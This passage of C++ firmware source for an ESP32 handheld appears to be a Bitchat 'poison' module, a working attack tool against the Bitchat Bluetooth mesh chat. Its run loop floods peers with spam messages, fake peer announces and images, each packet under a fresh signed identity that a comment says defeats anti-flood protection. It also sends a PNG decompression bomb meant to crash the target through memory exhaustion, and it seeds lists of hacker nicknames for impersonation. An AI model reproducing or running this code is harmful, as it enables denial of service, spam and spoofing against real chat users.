      if (time(nullptr) > 1700000000 || (clockWaitUntil_ && millis() > clockWaitUntil_) || ctx.key == '`' || ctx.nav == Nav::SELECT) {   // SELECT = Nav alias for '`' (skip) on keyboard-less devices
        bool ok = (time(nullptr) > 1700000000);
        if (ok) status(ctx, "Clock set", "peer will accept our packets", color::Green);
        else status(ctx, "Clock not set", "peer not transmitting -> rejected", color::Red);
        // V1 lets the clock status read (delay 700ms ok / 1600ms not ok) before askNum.
        runPhase_ = RP_PREP; prepUntil_ = millis() + (ok ? 700 : 1600);
      } else {
        if (millis() - lastDraw_ > 300) { lastDraw_ = millis(); status(ctx, "Mesh clock sync...", "talk in app  ENT/`=skip", color::Cyan); }
      }
      return Tick::CONTINUE;
    }
    if (runPhase_ == RP_PREP) {
      // V1 config layer: once the clock status has shown, run the full blocking
      // wizard (count + custom nick/msg/base lists or keyboard entry + file
      // browser for Send file). Mirrors V1 askNum/bcYesNo/bcPickList/promptInput/
      // bcPickFile. stop_ set => the user cancelled (e.g. file browser DEL).
      if (millis() > prepUntil_) {
        runConfigWizard(ctx);
        if (stop_) { finishRun(ctx); return Tick::CONTINUE; }
        beginRun(ctx);
      }
      return Tick::CONTINUE;
    }
    return runStep(ctx);   // RP_LOOP
  }

  void beginRun(Context& ctx) {
    runPhase_ = RP_LOOP; lastDraw_ = 0; stop_ = false; failStreak_ = 0;
    // Lists (nickList_/msgList_) are now populated by runConfigWizard per the
    // user's choices (custom .txt list, or empty => keyboard base text). Only the
    // IMG dir still needs enumerating; Send file's path comes from the browser.
    if (action_ == A_IMG_SPAM) prepFiles();
    st_ = RUN;
  }

  // One attack iteration per loop() tick (cooperative; BACK stays responsive).
  Tick runStep(Context& ctx) {
    int failCap = (action_ == A_IMG_BOMB) ? 3 : 6;   // V1 caps image-bomb reconnects at 3 (crashed target -> don't insist)
    if (stop_ || sent_ >= (uint32_t)count_ || failStreak_ >= failCap) { finishRun(ctx); return Tick::CONTINUE; }
    // Ensure a live connection (fresh identity per packet defeats anti-flood, so
    // we hold one link and only reconnect if it truly drops - V1 behaviour).
    if (!cli_->isConnected() || !chr_) {
      if (cli_->isConnected()) cli_->disconnect();
      if (!connectPeer()) { failStreak_++; if (action_ == A_IMG_BOMB) status(ctx, "Image bomb", (String("reconnect ") + failStreak_ + "/3 (target crashed?)").c_str(), color::Orange); delay(250); return Tick::CONTINUE; }
      failStreak_ = 0;
    }
    bcp::Phantom sp = bcp::makePhantom();                      // fresh identity each packet
    if (action_ == A_PUBLIC_SPAM) {
      String sn = nickList_.empty() ? (nick_ + String((int)sent_)) : nickList_[sent_ % nickList_.size()];
      { auto pl = bcp::buildAnnouncePayload(sp, sn);
        auto ap = bcp::buildPacket(bcp::T_ANNOUNCE, sp.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), sp.pub, sp.priv);
        chr_->writeValue(ap.data(), ap.size(), true); }
      if (!cli_->isConnected()) return Tick::CONTINUE;
      String m = msgList_.empty() ? (msg_ + " " + String((int)sent_)) : msgList_[sent_ % msgList_.size()];
      auto pk = bcp::buildPacket(bcp::T_MESSAGE, sp.id, bcp::TTL_DEFAULT, (const uint8_t*)m.c_str(), m.length(), sp.pub, sp.priv);
      chr_->writeValue(pk.data(), pk.size(), true);
      sent_++; runLabel_ = m;
      delay(20);
    } else if (action_ == A_GROW) {
      String nn = nickList_.empty() ? (base_ + String((int)sent_)) : nickList_[sent_ % nickList_.size()];
      auto pl = bcp::buildAnnouncePayload(sp, nn);
      auto ap = bcp::buildPacket(bcp::T_ANNOUNCE, sp.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), sp.pub, sp.priv);
      chr_->writeValue(ap.data(), ap.size(), true);
      sent_++; runLabel_ = nn;
      delay(20);
    } else if (action_ == A_IMG_SPAM) {
      if (files_.empty()) { stop_ = true; return Tick::CONTINUE; }
      String iname = files_[sent_ % files_.size()];
      String fp = imgDir_ + "/" + iname;
      { // V1 oversize feedback: show ">8Ko skip" on screen instead of dropping silently.
        fs::File tf = storage().open(fp.c_str(), "r", false);
        uint32_t tsz = tf ? tf.size() : 0; if (tf) tf.close();
        if (tsz > 8192) { runLabel_ = iname + " >8Ko skip"; sent_++;
          if (millis() - lastDraw_ > 80) { lastDraw_ = millis(); drawRun(ctx); } return Tick::CONTINUE; } }
      std::vector<uint8_t> bytes;
      if (!readSdFile(fp, bytes, 8192) || bytes.empty()) { sent_++; return Tick::CONTINUE; }
      // V1: custom list, else keyboard base with OPTIONAL random suffix (imgRnd_).
      String sn = !nickList_.empty() ? nickList_[sent_ % nickList_.size()]
                : (imgRnd_ ? (nick_ + String((long)random(0x1000, 0x10000), HEX)) : nick_);
      { auto apl = bcp::buildAnnouncePayload(sp, sn);
        auto ap = bcp::buildPacket(bcp::T_ANNOUNCE, sp.id, bcp::TTL_DEFAULT, apl.data(), apl.size(), sp.pub, sp.priv);
        chr_->writeValue(ap.data(), ap.size(), true); delay(350); }
      if (!cli_->isConnected()) return Tick::CONTINUE;
      auto tlv = bcp::buildFileTLV(iname.c_str(), mimeOf(iname), bytes.data(), bytes.size());
      // V1 per-image heap guard: buildPacket signs the image in place, so the single biggest alloc
      // is the packet (~tlv+86). Require a contiguous block a bit larger than tlv, else skip clean.
      if ((int)ESP.getMaxAllocHeap() < (int)tlv.size() + 1536) { status(ctx, "Skip (heap)", (iname + "  heap bas").c_str(), color::Orange); sent_++; return Tick::CONTINUE; }
      auto pk = bcp::buildPacket(bcp::T_FILE, sp.id, bcp::TTL_DEFAULT, tlv.data(), tlv.size(), sp.pub, sp.priv);
      int nf = 0;
      if (pk.size() <= 480) { chr_->writeValue(pk.data(), pk.size(), false); delay(150); }
      else bcp::sendFragmented(chr_, pk, bcp::T_FILE, sp.id, nf);
      sent_++; runLabel_ = iname;
      delay(60);
    } else if (action_ == A_SEND_FILE) {
      if (!sendPath_.length()) { stop_ = true; return Tick::CONTINUE; }
      std::vector<uint8_t> bytes;
      String iname = sendName_.length() ? sendName_ : baseName(sendPath_);
      if (!readSdFile(sendPath_, bytes, 8192) || bytes.empty()) { stop_ = true; return Tick::CONTINUE; }
      { auto apl = bcp::buildAnnouncePayload(sp, "ghost");
        auto ap = bcp::buildPacket(bcp::T_ANNOUNCE, sp.id, bcp::TTL_DEFAULT, apl.data(), apl.size(), sp.pub, sp.priv);
        chr_->writeValue(ap.data(), ap.size(), false); delay(1200); }
      auto tlv = bcp::buildFileTLV(iname.c_str(), mimeOf(iname), bytes.data(), bytes.size());
      auto pk = bcp::buildPacket(bcp::T_FILE, sp.id, bcp::TTL_DEFAULT, tlv.data(), tlv.size(), sp.pub, sp.priv);
      int nf = 0;
      if (pk.size() <= 480) chr_->writeValue(pk.data(), pk.size(), false);
      else bcp::sendFragmented(chr_, pk, bcp::T_FILE, sp.id, nf);
      sent_ = 1; stop_ = true; runLabel_ = iname;
    } else if (action_ == A_IMG_BOMB) {
      if ((int)ESP.getMaxAllocHeap() < (int)PNGBOMB_LEN * 2 + 4096) { status(ctx, "Low heap", "not enough RAM for bomb", color::Red); drawMenuDelay_ = millis() + 1400; finishRun(ctx); return Tick::CONTINUE; }
      if (!bombReady_) {
        sp_ = bcp::makePhantom();
        auto tlv = bcp::buildFileTLV("image.png", "image/png", PNGBOMB, PNGBOMB_LEN);
        bombPkt_ = bcp::buildPacket(bcp::T_FILE, sp_.id, bcp::TTL_DEFAULT, tlv.data(), tlv.size(), sp_.pub, sp_.priv);
        auto apl = bcp::buildAnnouncePayload(sp_, "ghost");
        bombAnn_ = bcp::buildPacket(bcp::T_ANNOUNCE, sp_.id, bcp::TTL_DEFAULT, apl.data(), apl.size(), sp_.pub, sp_.priv);
        bombReady_ = true;
      }
      if (sent_ > 0 && !cli_->isConnected()) { status(ctx, "Target crashed (OOM)", "link dropped after send", color::Green); drawMenuDelay_ = millis() + 1400; finishRun(ctx); return Tick::CONTINUE; }
      chr_->writeValue(bombAnn_.data(), bombAnn_.size(), true); delay(300);
      if (cli_->isConnected()) { int nf = 0; if (bcp::sendFragmented(chr_, bombPkt_, bcp::T_FILE, sp_.id, nf)) sent_++; }
      runLabel_ = "pngbomb";
      delay(250);
    }
    if (millis() - lastDraw_ > 120) { lastDraw_ = millis(); drawRun(ctx); }
    if (ctx.key == '`') stop_ = true;
    return Tick::CONTINUE;
  }

  void finishRun(Context& ctx) {
    if (cli_->isConnected() && chr_ && chr_->canNotify()) chr_->registerForNotify(nullptr);
    if (cli_->isConnected()) cli_->disconnect();
    status(ctx, "Done", (String(sent_) + " packets sent").c_str(), color::Cyan);
    drawMenuDelay_ = millis() + 1000;
    st_ = MENU;
  }

  // ---------------- NODE (discoverable GATT server) ----------------
  // V1 nodeMode: a FULL chat node (nick prompt, compose/send, scroll, roster,
  // "nick: message" UI with a senderID->nick map) - not a passive monitor. The nick
  // is asked once (shared g_chatNick, as in V1); beginNode() stands up the server.
  void startNode(Context& ctx) {
    if (bcp::g_chatNick.length()) { beginNode(ctx); return; }   // V1 asks only if unset
    askText(ctx, IN_NODENICK, "Your nick (def evil) >", String("evil"));
  }
  void beginNode(Context& ctx) {
    if (cli_->isConnected()) cli_->disconnect();
    teardownLog(); teardownChat();
    bcp::g_chat    = new (std::nothrow) std::deque<String>();
    bcp::g_nickMap = new (std::nothrow) std::map<String, String>();
    if (!bcp::g_chat || !bcp::g_nickMap) { status(ctx, "Low memory", nullptr, color::Red); drawMenuDelay_ = millis() + 1200; teardownChat(); st_ = MENU; return; }
    bcp::g_chatRx = 0;
    nodeConns_ = 0;
    me_ = bcp::makePhantom();
    // Build the GATT server/service/char ONCE and reuse across in-module re-entry
    // (Node -> BACK -> Node): NimBLE stores only the callback pointers and never
    // frees them, so recreating them each time orphaned a server callback, a char
    // callback, plus a duplicate service + descriptor on every re-entry (the client
    // cli_ is reused for the same reason). On full module exit() the arbiter's
    // deinit(false) frees the NimBLE-owned server/service/char and exit() deletes
    // our two callback objects + nulls srv_/nodeChar_, so the next enter rebuilds.
    if (!srv_) {
      srv_ = BLEDevice::createServer();
      srvCb_ = new NodeSrvCB(this);
      srv_->setCallbacks(srvCb_);
      BLEService* svc = srv_->createService(bcp::SVC_UUID);
      nodeChar_ = svc->createCharacteristic(bcp::CHR_UUID,
          BLECharacteristic::PROPERTY_READ | BLECharacteristic::PROPERTY_WRITE |
          BLECharacteristic::PROPERTY_WRITE_NR | BLECharacteristic::PROPERTY_NOTIFY);
      nodeChar_->addDescriptor(new BLE2902());
      charCb_ = new NodeCharCB(this);
      nodeChar_->setCallbacks(charCb_);
      svc->start();
    }
    BLEAdvertising* adv = BLEDevice::getAdvertising();
    if (adv) {                                 // null when BLE host is down (Tab5: BLE on C6, off phase 1)
      adv->addServiceUUID(bcp::SVC_UUID);
      adv->setScanResponse(true);
      BLEDevice::startAdvertising();
    }
    bcp::chatPush(String("* Node mode: discoverable as ") + bcp::g_chatNick);
    bcp::chatPush("* the phone can now connect to US");
    chatScroll_ = 0; chatLastTotal_ = 0; chatRoster_ = false; chatSending_ = false;
    lastAnn_ = 0; lastConns_ = -1; lastDraw_ = 0; lastRx_ = 0xFFFFFFFF;
    st_ = NODE;
  }
  // Keepalive / presence announce to connected peer(s) (V1 node announce lambda).
  void nodeAnnounce() {
    if (nodeConns_ <= 0 || !nodeChar_) return;
    auto pl = bcp::buildAnnouncePayload(me_, bcp::g_chatNick);
    auto pk = bcp::buildPacket(bcp::T_ANNOUNCE, me_.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), me_.pub, me_.priv);
    nodeChar_->setValue(pk.data(), pk.size()); nodeChar_->notify();
  }
  Tick doNode(Context& ctx) {
    // Roster modal (V1 chatRoster via ','): any nav returns to the node view.
    if (chatRoster_) {
      if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT || ctx.nav == Nav::LEFT) { chatRoster_ = false; lastRx_ = 0xFFFFFFFF; }
      return Tick::CONTINUE;
    }
    // Compose overlay (ENTER opened it): notify our message to the connected peer(s).
    if (chatSending_) {
      if (ctx.nav == Nav::BACK) { chatSending_ = false; lastRx_ = 0xFFFFFFFF; return Tick::CONTINUE; }
      if (ctx.key == '\b') { if (inBuf_.length()) inBuf_.remove(inBuf_.length() - 1); }
      else if (ctx.key >= ' ' && ctx.key < 127 && inBuf_.length() < 60) inBuf_ += ctx.key;
      if (ctx.nav == Nav::SELECT) {
        String m = inBuf_; m.trim();
        if (m.length() && nodeChar_ && nodeConns_ > 0 && ESP.getFreeHeap() > 20000) {
          auto pk = bcp::buildPacket(bcp::T_MESSAGE, me_.id, bcp::TTL_DEFAULT, (const uint8_t*)m.c_str(), m.length(), me_.pub, me_.priv);
          nodeChar_->setValue(pk.data(), pk.size()); nodeChar_->notify();
          bcp::chatPush(bcp::g_chatNick + " (toi): " + m);
        } else if (nodeConns_ <= 0) bcp::chatPush("* nobody connected (message not sent)");
        chatSending_ = false; chatScroll_ = 0; lastRx_ = 0xFFFFFFFF;
      }
      drawChatInput(ctx);
      return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::BACK) { teardownNode(); teardownChat(); st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    if (ctx.nav == Nav::UP)    { int mx = chatMaxScroll(ctx); if (chatScroll_ < mx) chatScroll_++; lastRx_ = 0xFFFFFFFF; }   // ';' = scroll back
    if (ctx.nav == Nav::DOWN)  { if (chatScroll_ > 0) chatScroll_--; lastRx_ = 0xFFFFFFFF; }                                 // '.' = scroll fwd
    if (ctx.nav == Nav::LEFT || ctx.key == 'r' || ctx.key == 'R') { chatRoster_ = true; drawChatRoster(ctx); return Tick::CONTINUE; }   // ',' or 'r' (PICKSET) = roster; StickS3 has no LEFT
    if (ctx.nav == Nav::SELECT){ inBuf_ = ""; chatSending_ = true; drawChatInput(ctx); return Tick::CONTINUE; }             // ENTER = write
    if (millis() - lastAnn_ > 8000) { lastAnn_ = millis(); nodeAnnounce(); }   // keepalive presence (V1: 8s)
    if (nodeConns_ != lastConns_) { lastConns_ = nodeConns_; lastRx_ = 0xFFFFFFFF;
      if (nodeConns_ > 0) { bcp::chatPush("* a peer connected to us"); lastAnn_ = millis(); nodeAnnounce(); } }
    if (bcp::g_chatRx != lastRx_ || millis() - lastDraw_ > 500) {
      lastRx_ = bcp::g_chatRx; lastDraw_ = millis();
      int cur;
      portENTER_CRITICAL(&bcp::g_mux);
      cur = bcp::g_chat ? (int)bcp::g_chat->size() : 0;
      portEXIT_CRITICAL(&bcp::g_mux);
      if (chatScroll_ > 0 && cur > chatLastTotal_) chatScroll_ += (cur - chatLastTotal_);
      chatLastTotal_ = cur;
      int mx = chatMaxScroll(ctx); if (chatScroll_ > mx) chatScroll_ = mx;
      drawChat(ctx);
    }
    return Tick::CONTINUE;
  }
  void teardownNode() {
    // Stop advertising but KEEP the server/service/char + callbacks alive so an
    // in-module re-entry (Node -> BACK -> Node) reuses them instead of leaking a
    // fresh set each time. They are released only on full module exit() (which runs
    // after the arbiter deinit(false)). The char callback stays wired: onWrite and
    // chatPush re-check g_chat/g_nickMap under g_mux and no-op once teardownChat()
    // has freed them, so there is no stale dispatch and no use-after-free.
    if (srv_) { BLEDevice::stopAdvertising(); delay(40); }
  }
  // Server callbacks (reach the module via the stored self pointer).
  class NodeSrvCB : public BLEServerCallbacks {
   public:
    explicit NodeSrvCB(BitchatPoisonModule* m) : m_(m) {}
    void onConnect(BLEServer*) override { m_->nodeConns_++; }
    void onDisconnect(BLEServer*) override { if (m_->nodeConns_ > 0) m_->nodeConns_--; BLEDevice::startAdvertising(); }
   private: BitchatPoisonModule* m_;
  };
  class NodeCharCB : public BLECharacteristicCallbacks {
   public:
    explicit NodeCharCB(BitchatPoisonModule* m) : m_(m) {}
    void onWrite(BLECharacteristic* c) override {
      auto v = c->getValue();               // Arduino String (native) or std::string (Tab5 C6 shim); both have length()/c_str()
      if (!v.length()) return;
      bcp::g_chatRx++;
      const uint8_t* d = (const uint8_t*)v.c_str(); size_t n = v.length();
      bcp::syncClockFromPacket(d, n);
      bcp::RxEvt ev;
      if (!bcp::parsePacket(d, n, ev)) return;
      String sid = String(ev.sender).substring(0, 16);
      // V1 g_nickMap: resolve the peer's real nick. Map mutations stay inside the
      // portMUX; chatPush() takes the same (non-recursive) lock, so it runs only
      // AFTER the critical section.
      if (ev.type == bcp::T_ANNOUNCE) {
        String prev;
        portENTER_CRITICAL(&bcp::g_mux);
        if (bcp::g_nickMap) { auto it = bcp::g_nickMap->find(sid); if (it != bcp::g_nickMap->end()) prev = it->second; (*bcp::g_nickMap)[sid] = ev.text; }
        portEXIT_CRITICAL(&bcp::g_mux);
        if (prev != ev.text && ev.text != "(announce)") bcp::chatPush("* " + ev.text + " is online");
      } else if (ev.type == bcp::T_MESSAGE) {
        String nick; bool found = false;
        portENTER_CRITICAL(&bcp::g_mux);
        if (bcp::g_nickMap) { auto it = bcp::g_nickMap->find(sid); if (it != bcp::g_nickMap->end()) { nick = it->second; found = true; } }
        portEXIT_CRITICAL(&bcp::g_mux);
        if (!found) nick = String("~") + sid.substring(0, 6);
        bcp::chatPush(nick + ": " + ev.text);
      } else if (ev.type == bcp::T_LEAVE) {
        String nick; bool found = false;
        portENTER_CRITICAL(&bcp::g_mux);
        if (bcp::g_nickMap) { auto it = bcp::g_nickMap->find(sid); if (it != bcp::g_nickMap->end()) { nick = it->second; found = true; } }
        portEXIT_CRITICAL(&bcp::g_mux);
        if (!found) nick = sid.substring(0, 6);
        bcp::chatPush("* " + nick + " a quitte");
      }
    }
   private: BitchatPoisonModule* m_;
  };

  // ---------------- CHAT (V1 chatMode: join a peer, real mesh participation) -----
  // Ask the nick first (TEXTIN overlay), then beginChat() connects to the selected
  // peer, announces our stable identity and enters the chat loop.
  void startChat(Context& ctx) {
    if (bcp::g_chatNick.length()) { beginChat(ctx); return; }   // V1 chatMode: asks the nick only if unset
    askText(ctx, IN_CHATNICK, "Your nick (def evil) >", String("evil"));
  }
  void chatAnnounce() {
    if (!cli_->isConnected() || !chr_) return;
    auto pl = bcp::buildAnnouncePayload(me_, bcp::g_chatNick);
    auto pk = bcp::buildPacket(bcp::T_ANNOUNCE, me_.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), me_.pub, me_.priv);
    chr_->writeValue(pk.data(), pk.size(), false);
  }
  void beginChat(Context& ctx) {
    status(ctx, "Chat: connecting...", peerLabel(sel_).c_str(), color::Cyan);
    if (!connectPeer()) { status(ctx, "Connect failed", nullptr, color::Red); drawMenuDelay_ = millis() + 1200; st_ = MENU; return; }
    teardownLog(); teardownChat();
    bcp::g_chat = new (std::nothrow) std::deque<String>();
    bcp::g_nickMap = new (std::nothrow) std::map<String, String>();
    if (!bcp::g_chat || !bcp::g_nickMap) { status(ctx, "Low memory", nullptr, color::Red); drawMenuDelay_ = millis() + 1200; teardownChat(); st_ = MENU; return; }
    bcp::g_chatRx = 0;
    if (chr_ && chr_->canNotify()) chr_->registerForNotify(bcp::chatNotifyCB);
    me_ = bcp::makePhantom();                 // stable identity for the whole session
    chatAnnounce();
    bcp::chatPush(String("* you joined the mesh as ") + bcp::g_chatNick);
    chatAnnOk_ = (time(nullptr) > 1700000000);
    chatScroll_ = 0; chatLastTotal_ = 0; chatRoster_ = false; chatSending_ = false;
    lastAnn_ = millis(); lastDraw_ = 0; lastRx_ = 0xFFFFFFFF;
    st_ = CHAT;
  }
  // V1 leave-on-exit: tell the mesh we quit (type 0x03, payload = nick).
  void leaveChat() {
    if (cli_ && cli_->isConnected() && chr_ && ESP.getFreeHeap() > 18000) {
      auto lpk = bcp::buildPacket(bcp::T_LEAVE, me_.id, bcp::TTL_DEFAULT,
                                  (const uint8_t*)bcp::g_chatNick.c_str(), bcp::g_chatNick.length(), me_.pub, me_.priv);
      chr_->writeValue(lpk.data(), lpk.size(), false);
      delay(80);
    }
  }
  void teardownChat() {
    if (cli_ && cli_->isConnected() && chr_ && chr_->canNotify()) chr_->registerForNotify(nullptr);
    // Null the globals under the lock BEFORE deleting, so an in-flight callback
    // (which rechecks the pointer under the same lock) sees nullptr, never an
    // object mid-destruction. delete runs after the section (frees off-lock).
    std::deque<String>*       oldChat;
    std::map<String, String>* oldMap;
    portENTER_CRITICAL(&bcp::g_mux);
    oldChat = bcp::g_chat; bcp::g_chat = nullptr;
    oldMap = bcp::g_nickMap; bcp::g_nickMap = nullptr;
    portEXIT_CRITICAL(&bcp::g_mux);
    delete oldChat;
    delete oldMap;
  }
  int chatMaxScroll(Context& ctx) {
    Display& d = ctx.display;
    int lh = lay::px(d, 10), top = lay::px(d, 14), maxRows = (d.height() - top - lay::px(d, 10)) / lh; if (maxRows < 1) maxRows = 1;
    int total;
    portENTER_CRITICAL(&bcp::g_mux);
    total = bcp::g_chat ? (int)bcp::g_chat->size() : 0;
    portEXIT_CRITICAL(&bcp::g_mux);
    return total > maxRows ? total - maxRows : 0;
  }
  Tick doChat(Context& ctx) {
    // Modal roster (V1 chatRoster): any nav returns to the chat.
    if (chatRoster_) {
      if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT || ctx.nav == Nav::LEFT) { chatRoster_ = false; lastRx_ = 0xFFFFFFFF; }
      return Tick::CONTINUE;
    }
    // Message compose overlay (ENTER opened it).
    if (chatSending_) {
      if (ctx.nav == Nav::BACK) { chatSending_ = false; lastRx_ = 0xFFFFFFFF; return Tick::CONTINUE; }
      if (ctx.key == '\b') { if (inBuf_.length()) inBuf_.remove(inBuf_.length() - 1); }
      else if (ctx.key >= ' ' && ctx.key < 127 && inBuf_.length() < 60) inBuf_ += ctx.key;
      if (ctx.nav == Nav::SELECT) {
        String m = inBuf_; m.trim();
        if (m.length() && cli_->isConnected() && chr_ && ESP.getFreeHeap() > 20000) {
          auto pk = bcp::buildPacket(bcp::T_MESSAGE, me_.id, bcp::TTL_DEFAULT, (const uint8_t*)m.c_str(), m.length(), me_.pub, me_.priv);
          chr_->writeValue(pk.data(), pk.size(), false);
          bcp::chatPush(bcp::g_chatNick + " (toi): " + m);
        }
        chatSending_ = false; chatScroll_ = 0; lastRx_ = 0xFFFFFFFF;   // back to live
      }
      drawChatInput(ctx);
      return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::BACK || !cli_->isConnected()) { leaveChat(); teardownChat(); st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    // Re-announce once the clock syncs from the mesh (first announce was stale).
    if (!chatAnnOk_ && time(nullptr) > 1700000000) { chatAnnOk_ = true; lastAnn_ = millis(); chatAnnounce(); bcp::chatPush("* clock set from mesh, presence confirmed"); }
    if (ctx.nav == Nav::UP)    { int mx = chatMaxScroll(ctx); if (chatScroll_ < mx) chatScroll_++; lastRx_ = 0xFFFFFFFF; }   // ';' = scroll back
    if (ctx.nav == Nav::DOWN)  { if (chatScroll_ > 0) chatScroll_--; lastRx_ = 0xFFFFFFFF; }                                 // '.' = scroll fwd
    if (ctx.nav == Nav::LEFT || ctx.key == 'r' || ctx.key == 'R') { chatRoster_ = true; drawChatRoster(ctx); return Tick::CONTINUE; }   // ',' or 'r' (PICKSET) = roster; StickS3 has no LEFT
    if (ctx.nav == Nav::SELECT){ inBuf_ = ""; chatSending_ = true; drawChatInput(ctx); return Tick::CONTINUE; }              // ENTER = write
    if (millis() - lastAnn_ > 20000) { lastAnn_ = millis(); chatAnnounce(); }   // keepalive presence
    if (bcp::g_chatRx != lastRx_ || millis() - lastDraw_ > 500) {
      lastRx_ = bcp::g_chatRx; lastDraw_ = millis();
      int cur;
      portENTER_CRITICAL(&bcp::g_mux);
      cur = bcp::g_chat ? (int)bcp::g_chat->size() : 0;
      portEXIT_CRITICAL(&bcp::g_mux);
      if (chatScroll_ > 0 && cur > chatLastTotal_) chatScroll_ += (cur - chatLastTotal_);   // keep view anchored in history
      chatLastTotal_ = cur;
      int mx = chatMaxScroll(ctx); if (chatScroll_ > mx) chatScroll_ = mx;
      drawChat(ctx);
    }
    return Tick::CONTINUE;
  }
  void drawChat(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    int lh = lay::px(d, 10), top = lay::px(d, 14), maxRows = (d.height() - top - lay::px(d, 10)) / lh; if (maxRows < 1) maxRows = 1;
    // Snapshot counts + visible slice under the lock, then draw from the copy.
    std::vector<String> lines; lines.reserve(maxRows);
    int npeers = 0, so = 0;
    portENTER_CRITICAL(&bcp::g_mux);
    {
      int total = bcp::g_chat ? (int)bcp::g_chat->size() : 0;
      if (bcp::g_nickMap) npeers = (int)bcp::g_nickMap->size();
      int maxScroll = total > maxRows ? total - maxRows : 0;
      so = chatScroll_; if (so < 0) so = 0; if (so > maxScroll) so = maxScroll;
      int start = (total > maxRows ? total - maxRows : 0) - so; if (start < 0) start = 0;
      if (bcp::g_chat) for (int r = 0; r < maxRows && start + r < total; r++) lines.push_back((*bcp::g_chat)[start + r]);
    }
    portEXIT_CRITICAL(&bcp::g_mux);
    d.setText(color::Green, color::Black, lay::body(d));
    char h[48]; snprintf(h, sizeof h, "Chat  %s  (%d peer%s)", bcp::g_chatNick.c_str(), npeers, npeers > 1 ? "s" : "");
    d.text(lay::px(d, 2), lay::px(d, 2), h);
    if (so > 0) { d.setText(color::Orange, color::Black, lay::body(d)); char hb[16]; snprintf(hb, sizeof hb, "HISTO-%d", so); d.text(d.width() - lay::px(d, 60), lay::px(d, 2), hb); }
    for (int r = 0; r < (int)lines.size(); r++) {
      const String& s = lines[r];
      Color col = s.startsWith("* ") ? color::Cyan : (s.indexOf(" (toi): ") > 0 ? color::Green : color::White);
      d.setText(col, color::Black, lay::body(d)); d.text(lay::px(d, 2), top + r * lh, s.substring(0, 52).c_str());
    }
    d.setText(color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d, 2), d.height() - lay::px(d, 9), d.width() < 240 ? (so > 0 ? ";/.scroll ,peers DELq" : "ENT=wr ;/.hist ,peer") : (so > 0 ? ";/.=scroll ,=peers DEL=quit" : "ENTER=write ;/.=histo ,=peers"));
    d.flush();
  }
  void drawChatRoster(Context& ctx) {
    // Snapshot the nick map (key/value copies) under the lock, build the display
    // rows and run drawListUI OUTSIDE it.
    std::vector<String> keys, vals;
    portENTER_CRITICAL(&bcp::g_mux);
    if (bcp::g_nickMap) for (auto& kv : *bcp::g_nickMap) { keys.push_back(kv.first); vals.push_back(kv.second); }
    portEXIT_CRITICAL(&bcp::g_mux);
    std::vector<String> rows;
    for (size_t i = 0; i < keys.size(); i++) rows.push_back(vals[i] + "  (" + keys[i].substring(0, 8) + ")");
    if (rows.empty()) rows.push_back("(no announced peer)");
    drawListUI(ctx, "Peers online", rows, 0, "DEL/ENT=back");
  }
  void drawChatInput(Context& ctx) {
    Display& d = ctx.display;
    d.fillRect(0, d.height() - lay::px(d, 26), d.width(), lay::px(d, 26), color::Black);
    d.setText(color::Cyan, color::Black, lay::title(d)); d.text(lay::px(d, 2), d.height() - lay::px(d, 24), (bcp::g_chatNick + ">").c_str());
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 60), d.height() - lay::px(d, 24), (inBuf_ + "_").c_str());
    d.flush();
  }

  // V1 bcSeedLists: ensure the SD list folders + default nick/message lists exist.
  void seedLists() {
    storage().mkdirs("/evil/bitchat/nicks");
    storage().mkdirs("/evil/bitchat/messages");
    storage().mkdirs("/evil/bitchat/img");
    storage().mkdirs("/evil/bitchat/send");   // V2 Send-file reads this folder (V1 used a full-card picker)
    if (!storage().exists("/evil/bitchat/nicks/hackers.txt")) {
      fs::File f = storage().open("/evil/bitchat/nicks/hackers.txt", "w", true);
      if (f) { f.print(F("ZeroCool\nAcidBurn\nCrashOverride\nLordNikon\nCerealKiller\nPhreak\nThePlague\nRazor\nBlade\nDadeMurphy\nKateLibby\nJoeyP\nNeo\nTrinity\nMorpheus\nCypher\nAgentSmith\nTheOracle\nTank\nDozer\nSwitch\nMouse\nApoc\nNiobe\nLink\nSeraph\nElliot\nMrRobot\nDarlene\nTyrell\nWhiteRose\nAngela\nTrenton\nMobley\nRomero\nfSociety\nCase\nMolly\nWintermute\nArmitage\nDixie\nRiviera\n3Jane\nJohnny\nAltCunningham\nRogue\nJudy\nPanam\nTakemura\nAdamSmasher\nRacheBartmoss\nSpiderMurphy\nJackie\nTBug\nDexter\nDeckard\nRoyBatty\nPris\nRachael\nGaff\nZhora\nLeon\nMotoko\nBatou\nTogusa\nAramaki\nPuppetMaster\nFlynn\nClu\nTron\nRam\nSark\nYori\nQuorra\nJoshua\nWOPR\nLightman\nBishop\nCosmo\nWhistler\nAidenPearce\nMarcus\nDedSec\nWrench\nSitara\nLain\nStuxnet\nAnonymous\nGuyFawkes\nGlitch\nNullByte\nRoot\nDaemon\nKernel\nSegfault\nOverflow\nPhantom\nSpectre\nMeltdown\nHeartbleed\nTrojan\nPayload\nExploit\nRootkit\nBotnet\nFirewall\nOnion\nDarknet\nCipher\nHashcat\nMetasploit\nNmap\nKali\nMitnick\nPhreaker\nWarlock\nCyberdyne\nSkyNet\nHAL9000\nWopr\nGLaDOS\nShodan\n")); f.close(); }
    }
    if (!storage().exists("/evil/bitchat/messages/quotes.txt")) {
      fs::File f = storage().open("/evil/bitchat/messages/quotes.txt", "w", true);
